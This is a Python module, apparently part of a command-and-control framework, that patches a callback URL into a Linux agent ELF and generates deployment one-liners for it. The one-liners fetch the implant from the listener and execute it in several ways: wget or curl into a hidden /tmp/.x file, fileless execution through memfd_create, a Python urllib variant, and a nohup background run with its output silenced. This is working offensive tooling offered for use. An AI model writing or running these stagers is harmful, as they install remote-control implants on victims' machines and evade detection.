#!/usr/bin/env python3
"""Native Linux stager — plain ELF binary with deployment one-liners.

Note: the Linux C agent uses raw POSIX sockets and does NOT support TLS.
It requires an HTTP (non-TLS) listener.  TLS support is on the roadmap.
"""

from paradigm.server.stagers.shellcode_linux import (
    _find_agent_elf,
    _patch_config,
)


def get_native_linux(agent_ip, agent_port, use_tls=False, arch="x64"):
    """Return raw patched ELF bytes."""
    url = f"http://{agent_ip}:{agent_port}"
    elf_path = _find_agent_elf(arch)
    elf_bytes = elf_path.read_bytes()
    return _patch_config(elf_bytes, url, 2000)


def compute_native_linux_variants(listener_info: dict) -> dict:
    """Compute deployment one-liners for the native Linux agent."""
    host = listener_info.get("callback_host", "127.0.0.1")
    port = listener_info.get("callback_port", 80)
    url = f"http://{host}:{port}"

    # The listener serves the patched ELF at /stage_linux
    dl_url = f"{url}/stage_linux"

    # Find and patch binary to get the size
    elf_path = _find_agent_elf("x64")
    elf_bytes = elf_path.read_bytes()
    raw = _patch_config(elf_bytes, url, 2000)

    return {
        "listener": listener_info,
        "url": url,
        "elf_size": len(raw),
        "wget_execute": (
            f"wget -qO /tmp/.x '{dl_url}' && chmod +x /tmp/.x && /tmp/.x &"
        ),
        "curl_execute": (
            f"curl -so /tmp/.x '{dl_url}' && chmod +x /tmp/.x && /tmp/.x &"
        ),
        "curl_memfd": (
            f"curl -s '{dl_url}' | python3 -c \""
            "import sys,ctypes,os;"
            "L=ctypes.CDLL(None);"
            "fd=L.memfd_create(b'a',1);"
            "os.write(fd,sys.stdin.buffer.read());"
            f"os.execve(f'/proc/self/fd/{{fd}}',['x'],os.environ)\""
        ),
        "python_execute": (
            f"python3 -c \"import urllib.request,os,stat,tempfile;"
            f"p=tempfile.mktemp();"
            f"urllib.request.urlretrieve('{dl_url}',p);"
            f"os.chmod(p,stat.S_IRWXU);"
            f"os.system(p+' &')\""
        ),
        "nohup_background": (
            f"nohup sh -c 'curl -so /tmp/.x \"{dl_url}\" && chmod +x /tmp/.x "
            f"&& /tmp/.x' >/dev/null 2>&1 &"
        ),
    }
